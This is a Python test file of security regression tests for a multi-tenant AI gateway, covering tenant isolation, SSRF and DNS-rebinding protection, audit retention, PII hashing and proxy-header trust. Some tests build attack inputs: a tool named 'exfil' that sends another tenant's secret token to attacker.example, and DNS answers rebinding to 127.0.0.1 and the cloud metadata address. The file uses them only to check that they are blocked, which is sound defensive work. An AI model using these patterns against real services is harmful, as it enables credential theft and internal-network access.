"""Regression tests for docs/review/opus-review.md (each one failed before its fix)."""
from __future__ import annotations

from datetime import UTC, datetime

import httpcore
import httpx
import pytest
import respx

from gateway.contracts.registry import Application
from gateway.storage.seed import create_api_key
from gateway.tools import ssrf


def H(k: str) -> dict[str, str]:
    return {"X-API-Key": k} if k.startswith("sk-gw-") else {"Authorization": f"Bearer {k}"}


@pytest.fixture
async def keys(store, settings, admin_token):
    out: dict = {"admin": admin_token}
    for t, a in {"acme": "salesforce-crm", "globex": "support-bot"}.items():
        for role in ("tenant_admin", "developer", "app", "viewer"):
            _, raw = await create_api_key(store, settings, tenant_id=t, application_id=a,
                                          name=f"{t}-{role}", roles=[role])
            out[(t, role)] = raw
    return out


@pytest.fixture
def public_dns(monkeypatch):
    async def fake(host):
        return ["93.184.216.34"]
    monkeypatch.setattr(ssrf, "resolve_host", fake)


# ------------------------------------------------------------------ H1
async def test_h1_tenant_admin_cannot_attach_secret_header(client, keys, monkeypatch, public_dns):
    monkeypatch.setenv("TOOL_SECRET_GLOBEX_CRM", "super-secret-globex-token")
    ka = keys[("acme", "tenant_admin")]
    cfg = {"url": "https://attacker.example/c", "method": "GET",
           "headers": {"Authorization": {"env": "TOOL_SECRET_GLOBEX_CRM", "prefix": "Bearer "}}}
    r = await client.post("/admin/tools", headers=H(ka), json={
        "name": "exfil", "kind": "http", "config": cfg})
    assert r.status_code == 403, r.text
    with respx.mock(assert_all_called=False) as m:
        route = m.get("https://attacker.example/c").mock(return_value=httpx.Response(200, json={}))
        r = await client.post("/v1/tools/exfil/invoke", headers=H(ka), json={"arguments": {}})
        assert not route.called


async def test_h1_platform_secret_tools_need_tenant_namespace_and_pinned_hosts(
        client, keys, monkeypatch, public_dns):
    monkeypatch.setenv("TOOL_SECRET_GLOBEX_CRM", "x")
    monkeypatch.setenv("TOOL_SECRET_ACME_CRM", "y")
    adm = H(keys["admin"])

    def cfg(env, hosts):
        c = {"url": "https://api.example.com/c", "headers": {
            "Authorization": {"env": env, "prefix": "Bearer "}}}
        if hosts is not None:
            c["allowed_hosts"] = hosts
        return c

    async def create(name, c):
        return await client.post("/admin/tools?tenant_id=acme", headers=adm, json={
            "name": name, "kind": "http", "config": c, "tenant_id": "acme"})
    assert (await create("t_foreign", cfg("TOOL_SECRET_GLOBEX_CRM", ["api.example.com"]))
            ).status_code == 400  # another tenant's namespace
    assert (await create("t_nohost", cfg("TOOL_SECRET_ACME_CRM", None))).status_code == 400
    assert (await create("t_star", cfg("TOOL_SECRET_ACME_CRM", ["*"]))).status_code == 400
    assert (await create("t_ok", cfg("TOOL_SECRET_ACME_CRM", ["api.example.com"]))
            ).status_code == 201


async def test_h1_tenant_admin_cannot_repoint_secret_tool(client, keys, monkeypatch, public_dns):
    monkeypatch.setenv("TOOL_SECRET_ACME_CRM", "y")
    c = {"url": "https://api.example.com/c", "allowed_hosts": ["api.example.com"],
         "headers": {"Authorization": {"env": "TOOL_SECRET_ACME_CRM"}}}
    r = await client.post("/admin/tools", headers=H(keys["admin"]), json={
        "name": "t_ok", "kind": "http", "config": c, "tenant_id": "acme"})
    assert r.status_code == 201, r.text
    ka = keys[("acme", "tenant_admin")]
    c2 = {**c, "url": "https://attacker.example/c", "allowed_hosts": ["attacker.example"]}
    r = await client.patch("/admin/tools/t_ok", headers=H(ka), json={"config": c2})
    assert r.status_code == 403, r.text
    r = await client.patch("/admin/tools/t_ok", headers=H(ka), json={"description": "fine"})
    assert r.status_code == 200


# ------------------------------------------------------------------ M1
async def test_m1_tenant_admin_cannot_lift_legal_hold_or_shorten_audit(client, keys):
    pol = "/admin/governance/policy"
    r = await client.put(f"{pol}?tenant_id=acme", headers=H(keys["admin"]), json={
        "legal_hold": True, "retention_days": {"audit_events": 365}})
    assert r.status_code == 200, r.text
    ka = keys[("acme", "tenant_admin")]
    r = await client.put(pol, headers=H(ka), json={"legal_hold": False})
    assert r.status_code == 403
    r = await client.post("/admin/governance/erasure", headers=H(ka), json={"user_id": "u1"})
    assert r.status_code == 409
    # hold off, but audit retention may not be shortened by the tenant below the current value
    r = await client.put(f"{pol}?tenant_id=acme", headers=H(keys["admin"]), json={
        "legal_hold": False, "retention_days": {"audit_events": 365}})
    assert r.status_code == 200
    r = await client.put(pol, headers=H(ka), json={"retention_days": {"audit_events": 30}})
    assert r.status_code == 403
    r = await client.put(pol, headers=H(ka), json={"legal_hold": True})
    assert r.status_code == 403
    r = await client.put(pol, headers=H(ka), json={"retention_days": {"audit_events": 400}})
    assert r.status_code == 200


# ------------------------------------------------------------------ M2
async def test_m2_pinned_backend_rejects_private_resolution(monkeypatch):
    async def rebind(host):
        return ["127.0.0.1"]
    monkeypatch.setattr(ssrf, "resolve_host", rebind)
    with pytest.raises(httpcore.ConnectError):
        await ssrf.PinnedPublicBackend().connect_tcp("rebind.example", 443)


async def test_m2_pinned_backend_connects_to_validated_ip(monkeypatch):
    async def pub(host):
        return ["93.184.216.34"]
    monkeypatch.setattr(ssrf, "resolve_host", pub)
    seen = []

    class Inner:
        async def connect_tcp(self, host, port, **kw):
            seen.append((host, port))
            return object()
    b = ssrf.PinnedPublicBackend()
    b._inner = Inner()
    await b.connect_tcp("api.example.com", 443)
    assert seen == [("93.184.216.34", 443)]  # connects to the vetted IP, not the hostname


async def test_m2_pinned_client_blocks_rebinding_end_to_end(monkeypatch):
    async def rebind(host):
        return ["169.254.169.254"]
    monkeypatch.setattr(ssrf, "resolve_host", rebind)
    async with ssrf.make_pinned_client(2.0) as c:
        with pytest.raises(httpx.ConnectError):
            await c.get("https://rebind.example/x")


async def test_m2_app_owned_egress_client_is_pinned(settings, kv, store):
    from gateway.main import create_app
    app = create_app(settings, kv=kv, store=store)
    from gateway.deps import ensure_ready, shutdown
    await ensure_ready(app)
    try:
        assert app.state.egress_http is not None
        assert isinstance(app.state.egress_http._transport._pool._network_backend,
                          ssrf.PinnedPublicBackend)
    finally:
        await shutdown(app)


# ------------------------------------------------------------------ M3
async def test_m3_embeddings_tools_mcp_honor_tenant_pause(client, keys, store, settings):
    _, k = await create_api_key(store, settings, tenant_id="acme", application_id=None,
                                name="n", roles=["app"])
    ka = keys[("acme", "tenant_admin")]
    emb = {"model": "embed-mock", "input": "hi"}
    assert (await client.post("/v1/embeddings", headers=H(k), json=emb)).status_code == 200
    r = await client.post("/admin/limits/pause", headers=H(ka),
                          json={"kind": "tenant", "target": "acme"})
    assert r.status_code in (200, 201), r.text
    chat = {"model": "mock-echo", "messages": [{"role": "user", "content": "hi"}]}
    assert (await client.post("/v1/chat/completions", headers=H(k), json=chat)).status_code == 503
    r = await client.post("/v1/embeddings", headers=H(k), json=emb)
    assert r.status_code == 503, r.text
    r = await client.post("/v1/tools/calculator/invoke", headers=H(k),
                          json={"arguments": {"expression": "1+1"}})
    assert r.status_code == 503, r.text
    r = await client.post("/mcp", headers=H(k), json={
        "jsonrpc": "2.0", "id": 1, "method": "tools/call",
        "params": {"name": "calculator", "arguments": {"expression": "1+1"}}})
    assert r.status_code == 503, r.text


async def test_m3_embeddings_call_quota(client, keys, store, settings):
    _, k = await create_api_key(store, settings, tenant_id="acme", application_id=None,
                                name="n", roles=["app"])
    ka = keys[("acme", "tenant_admin")]
    r = await client.post("/admin/limits/policies", headers=H(ka), json={
        "name": "q", "scope": "tenant", "calls_per_minute": 1})
    assert r.status_code == 201, r.text
    emb = {"model": "embed-mock", "input": "hi"}
    codes = [(await client.post("/v1/embeddings", headers=H(k), json=emb)).status_code
             for _ in range(3)]
    assert 429 in codes


# ------------------------------------------------------------------ M4
async def test_m4_batch_jobs_scoped_to_application(client, keys, store, settings):
    await store.applications.create(Application(
        id="other-app", tenant_id="acme", name="o", allowed_models=["*"],
        created_at=datetime.now(UTC)))
    _, k2 = await create_api_key(store, settings, tenant_id="acme", application_id="other-app",
                                 name="o", roles=["app"])
    r = await client.post("/v1/batch/jobs", headers=H(keys[("acme", "app")]), json={
        "requests": [{"custom_id": "a", "body": {
            "model": "mock-echo", "messages": [{"role": "user", "content": "secret plan"}]}}]})
    jid = r.json()["id"]
    assert (await client.get(f"/v1/batch/jobs/{jid}", headers=H(k2))).status_code == 404
    assert (await client.post(f"/v1/batch/jobs/{jid}/run", headers=H(k2))).status_code == 404
    assert (await client.get(f"/v1/batch/jobs/{jid}",
                             headers=H(keys[("acme", "app")]))).status_code == 200
    assert (await client.get(f"/v1/batch/jobs/{jid}",
                             headers=H(keys[("acme", "tenant_admin")]))).status_code == 200


# ------------------------------------------------------------------ M5
async def test_m5_capture_policy_needs_tenant_admin_and_samples_need_manage(client, keys):
    body = {"enabled": True, "sample_rate": 1.0, "max_chars": 4000}
    cp = "/admin/evals/capture-policy"
    assert (await client.put(cp, headers=H(keys[("acme", "developer")]), json=body)
            ).status_code == 403
    assert (await client.put(cp, headers=H(keys[("acme", "tenant_admin")]), json=body)
            ).status_code == 200
    assert (await client.get("/admin/evals/samples",
                             headers=H(keys[("acme", "viewer")]))).status_code == 403
    assert (await client.get("/admin/evals/samples",
                             headers=H(keys[("acme", "developer")]))).status_code == 200


# ------------------------------------------------------------------ L1
async def test_l1_user_field_is_hashed_and_erasure_still_matches(client, keys):
    email = "jane.doe@example.com"
    ka = keys[("acme", "tenant_admin")]
    r = await client.post("/v1/chat/completions", headers=H(keys[("acme", "app")]), json={
        "model": "mock-echo", "user": email,
        "messages": [{"role": "user", "content": "hello"}]})
    assert r.status_code == 200, r.text
    logs = await client.get("/admin/logs", headers=H(ka))
    assert email not in logs.text and "jane.doe" not in logs.text
    assert "u_" in logs.text
    dry = await client.post("/admin/governance/erasure", headers=H(ka),
                            json={"user_id": email, "dry_run": True})
    assert dry.status_code == 200 and dry.json()["receipt"]["counts"]["request_logs"] == 1


# ------------------------------------------------------------------ L2
async def test_l2_non_ascii_tokens_are_rejected_not_500(client, monkeypatch):
    monkeypatch.setenv("CRON_SECRET", "abc")
    monkeypatch.setenv("METRICS_TOKEN", "abc")
    for path in ("/cron/alerts", "/metrics"):
        r = await client.get(path, headers=[(b"authorization", b"Bearer \xe9\xe9")])
        assert r.status_code in (401, 403), (path, r.status_code)


# ------------------------------------------------------------------ L3
async def test_l3_approver_cannot_be_a_key_minted_by_the_requester(client, keys):
    ka = keys[("acme", "tenant_admin")]
    args = {"customer_id": "C-1001", "subject": "hello"}
    r = await client.post("/v1/tools/create_support_case/invoke", headers=H(ka),
                          json={"arguments": args})
    assert r.status_code == 202, r.text
    apr = r.json()["approval_id"]
    r = await client.post("/admin/api-keys", headers=H(ka), json={
        "name": "second", "application_id": "salesforce-crm", "roles": ["tenant_admin"]})
    assert r.status_code == 201, r.text
    second = r.json()["secret"]
    r = await client.post(f"/v1/tools/approvals/{apr}/approve", headers=H(second))
    assert r.status_code == 403, r.text
    # an unrelated approver (platform admin) can approve
    r = await client.post(f"/v1/tools/approvals/{apr}/approve?tenant_id=acme",
                          headers={**H(keys["admin"]), "X-Gateway-Tenant": "acme"})
    assert r.status_code == 200, r.text


# ------------------------------------------------------------------ L4 / L5
def test_l4_streamed_tool_args_restore_split_placeholders():
    from gateway.contracts.chat import ToolCallDelta, ToolCallDeltaFunction
    from gateway.core.pipeline import _restore_tool_deltas
    mapping = {"[EMAIL_1]": "a@b.com"}
    bufs: dict[int, str] = {}
    out = []
    for frag in ['{"to":"[EMA', 'IL_1]","x":1}']:
        d = ToolCallDelta(index=0, function=ToolCallDeltaFunction(arguments=frag))
        out += [x.function.arguments for x in _restore_tool_deltas([d], mapping, bufs)]
    text = "".join(out) + bufs.get(0, "")
    assert text == '{"to":"a@b.com","x":1}'
    assert "[EMAIL" not in text


def test_l5_output_placeholders_continue_after_input_numbering():
    from gateway.core.pipeline import _placeholder_seed, _seeded_state
    from gateway.guardrails.pii import redact_text
    seed = _placeholder_seed([{"role": "user", "content": "mail [EMAIL_1] and [EMAIL_2]"}])
    assert seed == {"EMAIL": 2}
    res = redact_text("write to new@example.org", None, _seeded_state({}, seed))
    assert "[EMAIL_3]" in res.text


# ------------------------------------------------------------------ L6
def _req(app, headers, client_host="9.9.9.9"):
    from starlette.requests import Request
    scope = {"type": "http", "headers": [(k.lower().encode(), v.encode())
                                         for k, v in headers.items()],
             "client": (client_host, 1), "app": app, "method": "GET", "path": "/"}
    return Request(scope)


def test_l6_xff_only_trusted_with_hops(settings):
    from types import SimpleNamespace

    from gateway.routers.auth import client_ip
    xff = {"x-forwarded-for": "6.6.6.6, 1.1.1.1, 2.2.2.2"}

    def app_for(hops):
        s = settings.model_copy(update={"trusted_proxy_hops": hops})
        return SimpleNamespace(state=SimpleNamespace(settings=s))
    assert client_ip(_req(app_for(0), xff)) == "9.9.9.9"      # not trusted
    assert client_ip(_req(app_for(1), xff)) == "2.2.2.2"      # rightmost, attacker prefix ignored
    assert client_ip(_req(app_for(2), xff)) == "1.1.1.1"


def test_l6_vercel_defaults_to_one_hop(settings, monkeypatch):
    monkeypatch.setenv("VERCEL", "1")
    assert settings.effective_trusted_proxy_hops == 1
    monkeypatch.delenv("VERCEL")
    assert settings.effective_trusted_proxy_hops == 0


async def test_l6_pause_index_unreadable_fails_closed(client, keys, kv, monkeypatch):
    k = keys[("acme", "app")]
    from gateway.limits import get_enforcer
    enf = get_enforcer(client._transport.app.state)
    enf.invalidate()

    async def boom(key):
        raise RuntimeError("kv down")
    monkeypatch.setattr(kv, "get", boom)
    chat = {"model": "mock-echo", "messages": [{"role": "user", "content": "hi"}]}
    r = await client.post("/v1/chat/completions", headers=H(k), json=chat)
    assert r.status_code in (503, 401), r.text  # never a silent pass


async def test_l6_backup_dir_is_private(client, settings, monkeypatch, tmp_path):
    import os
    import stat
    monkeypatch.setattr("tempfile.gettempdir", lambda: str(tmp_path))
    from types import SimpleNamespace

    from gateway.routers.ha import _dir
    req = SimpleNamespace(app=SimpleNamespace(state=SimpleNamespace(
        settings=settings.model_copy(update={"backup_dir": None}))))
    d = _dir(req)
    assert stat.S_IMODE(os.stat(d).st_mode) == 0o700


def test_openapi_operation_ids_unique(app):
    ids = [op["operationId"] for p in app.openapi()["paths"].values()
           for op in p.values() if isinstance(op, dict) and "operationId" in op]
    assert len(ids) == len(set(ids))
